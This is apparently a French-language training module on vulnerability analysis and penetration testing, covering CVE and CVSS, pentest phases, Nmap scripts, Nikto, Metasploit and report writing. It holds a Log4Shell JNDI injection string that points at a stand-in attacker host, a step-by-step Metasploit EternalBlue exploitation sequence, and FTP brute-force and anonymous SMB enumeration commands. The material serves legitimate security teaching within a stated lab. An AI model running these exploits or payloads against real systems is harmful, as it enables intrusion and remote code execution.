# 06 - Analyse de vulnérabilités

## Objectifs pédagogiques

- Comprendre le cycle de vie d'une vulnérabilité
- Maîtriser les outils de scan et d'analyse (Nmap scripts, Nikto, Metasploit)
- Comprendre le scoring CVSS et la base de données CVE
- Réaliser un pentest basique sur un environnement contrôlé
- Produire un rapport de vulnérabilités

---

## Avertissement éthique

> L'analyse de vulnérabilités sur des systèmes **sans autorisation explicite** est un délit puni par la loi (article 323-1 du Code pénal — loi Godfrain). Toutes les manipulations de ce module se font **exclusivement** sur l'environnement Docker fourni.

---

## 1. Cycle de vie d'une vulnérabilité

```
Découverte → Publication CVE → Exploitation → Patch disponible → Déploiement du patch
     ↑                                ↑
  Zero-day                    Fenêtre de risque
  (aucun patch)               (patch dispo mais non appliqué)
```

### Les acteurs

| Acteur | Rôle |
|--------|------|
| **Chercheur en sécurité** | Découvre et documente la vulnérabilité |
| **MITRE** | Attribue les identifiants CVE |
| **NVD (NIST)** | Base de données nationale des vulnérabilités (scoring CVSS) |
| **Éditeur** | Publie un patch |
| **Administrateur** | Applique le patch |

### Bug bounty

Les entreprises rémunèrent les chercheurs qui leur signalent des vulnérabilités de façon responsable (**responsible disclosure**). Plateformes : HackerOne, Bugcrowd, YesWeHack.

---

## 2. CVE et CVSS

### CVE (Common Vulnerabilities and Exposures)

Format : `CVE-ANNÉE-NUMÉRO`

Exemple : **CVE-2021-44228** = Log4Shell (vulnérabilité critique dans la bibliothèque Java Log4j)

```
CVE-2021-44228 :
- Bibliothèque : Apache Log4j 2.x
- Type : Remote Code Execution (RCE)
- CVSS : 10.0 (critique)
- Impact : Exécution de code arbitraire à distance
- Exploit : Envoyer une chaîne ${jndi:ldap://attaquant.com/exploit} dans n'importe quel champ loggé
```

### CVSS (Common Vulnerability Scoring System)

Le score CVSS (version 3.1) est un score de 0 à 10 évaluant la criticité d'une vulnérabilité.

| Score | Criticité | Action recommandée |
|-------|-----------|-------------------|
| 0 | Nul | — |
| 0.1 - 3.9 | Faible | Patch lors de la prochaine maintenance |
| 4.0 - 6.9 | Moyen | Patch planifié (30 jours) |
| 7.0 - 8.9 | Élevé | Patch urgent (7 jours) |
| 9.0 - 10.0 | Critique | Patch immédiat (24-48h) |

**Métriques CVSS :**
- **Vecteur d'attaque** : réseau / adjacent / local / physique
- **Complexité** : faible / élevée
- **Privilèges requis** : aucun / faibles / élevés
- **Interaction utilisateur** : aucune / requise
- **Impact** : confidentialité / intégrité / disponibilité (faible / élevé)

---

## 3. Méthodologie de pentest

Le **pentest** (test d'intrusion) est une simulation d'attaque autorisée pour identifier les vulnérabilités avant un attaquant réel.

### Phases d'un pentest

```
1. Reconnaissance  → Collecter des informations sur la cible
2. Scan            → Identifier les services et vulnérabilités
3. Exploitation    → Tenter d'exploiter les vulnérabilités
4. Post-exploitation → Évaluer l'impact (pivot, élévation de privilèges)
5. Rapport         → Documenter et prioriser les vulnérabilités trouvées
```

### Types de pentest

| Type | Description | Connaissance de la cible |
|------|-------------|------------------------|
| **Black box** | L'auditeur ne connaît rien du système | Aucune |
| **Grey box** | L'auditeur a quelques informations | Partielle |
| **White box** | L'auditeur a accès aux sources, schémas | Complète |

---

## 4. Outils d'analyse de vulnérabilités

### Nmap — scripts NSE

Les scripts NSE (Nmap Scripting Engine) permettent de détecter des vulnérabilités.

```bash
# Scanner les vulnérabilités connues
nmap --script vuln 192.168.1.10

# Détecter SMB vulnérable à EternalBlue (MS17-010)
nmap --script smb-vuln-ms17-010 192.168.1.10

# Scripts d'authentification par défaut
nmap --script auth 192.168.1.10

# Scripts de découverte
nmap --script discovery 192.168.1.10

# Tous les scripts de la catégorie "safe"
nmap --script safe 192.168.1.10
```

### Nikto — scanner web

```bash
# Scan basique d'un serveur web
nikto -h http://192.168.1.10

# Scan avec SSL
nikto -h https://192.168.1.10 -ssl

# Exporter le rapport
nikto -h http://192.168.1.10 -o rapport.html -Format htm
```

Nikto détecte : fichiers sensibles exposés, versions vulnérables, mauvaises configurations, headers manquants.

### Metasploit Framework

Metasploit est le framework de pentest le plus utilisé. Il contient des milliers d'exploits, payloads et modules auxiliaires.

```bash
# Lancer Metasploit
msfconsole

# Chercher un exploit
search ms17-010

# Utiliser un module
use exploit/windows/smb/ms17_010_eternalblue

# Voir les options
show options

# Configurer la cible
set RHOSTS 192.168.1.10
set LHOST 192.168.1.5   # IP attaquant

# Lancer l'exploit
run
```

### Searchsploit — base de données d'exploits locale

```bash
# Chercher des exploits pour un service
searchsploit apache 2.4

# Chercher pour Windows 7
searchsploit windows 7 smb

# Copier un exploit dans le répertoire courant
searchsploit -m 39161
```

---

## 5. Enumération de services

### Services courants et leurs vulnérabilités typiques

| Service | Port | Vulnérabilités fréquentes |
|---------|------|--------------------------|
| SSH | 22 | Version obsolète, auth par mot de passe faible |
| FTP | 21 | Authentification anonyme, FTP en clair |
| Telnet | 23 | Tout en clair — ne jamais utiliser |
| SMTP | 25 | Open relay, enumération d'utilisateurs |
| HTTP | 80 | Voir module 04 |
| SMB | 445 | EternalBlue (MS17-010), accès anonyme |
| RDP | 3389 | Bruteforce, BlueKeep (CVE-2019-0708) |
| MySQL | 3306 | Accès root sans mot de passe, exposé sur Internet |

### Enumération FTP

```bash
# Tester l'accès anonyme
ftp 192.168.1.10
# login : anonymous
# password : anything@email.com

# Avec Nmap
nmap --script ftp-anon,ftp-brute 192.168.1.10
```

### Enumération SMB

```bash
# Lister les partages SMB
smbclient -L //192.168.1.10 -N

# Se connecter à un partage
smbclient //192.168.1.10/share -N

# Enumérer avec Nmap
nmap --script smb-enum-shares,smb-enum-users 192.168.1.10
```

---

## 6. Rédiger un rapport de vulnérabilités

Un rapport de pentest comprend :

### Structure type

```
1. Résumé exécutif (pour la direction)
   - Périmètre audité
   - Nombre de vulnérabilités par criticité
   - Risque global

2. Méthodologie
   - Outils utilisés
   - Dates et conditions du test

3. Résultats détaillés (pour les techniciens)
   Pour chaque vulnérabilité :
   - Titre
   - CVE / CVSS si applicable
   - Description technique
   - Preuve (capture d'écran, log)
   - Impact (CIA)
   - Recommandation

4. Plan de remédiation priorisé
```

### Exemple de fiche de vulnérabilité

```
Titre       : Authentification anonyme FTP activée
Criticité   : Élevée (CVSS 7.5)
Description : Le serveur FTP (vsftpd 2.3.4) accepte les connexions anonymes
              sans mot de passe. Des fichiers de configuration sensibles
              sont accessibles en lecture.
Preuve      : [capture de la session FTP anonyme]
Impact      : Confidentialité — des données internes sont exposées
Correction  : Désactiver l'accès anonyme dans /etc/vsftpd.conf :
              anonymous_enable=NO
```

---

## À retenir

- **CVE** : identifiant unique d'une vulnérabilité ; **CVSS** : score de criticité 0-10
- **Zero-day** : vulnérabilité sans patch — très dangereuse
- **Pentest** : simulation d'attaque **autorisée** — toujours avec un mandat écrit
- **Nmap NSE** : détection de vulnérabilités intégrée
- **Metasploit** : framework d'exploitation professionnel
- Un rapport de pentest doit être **actionnable** : priorisation + corrections concrètes
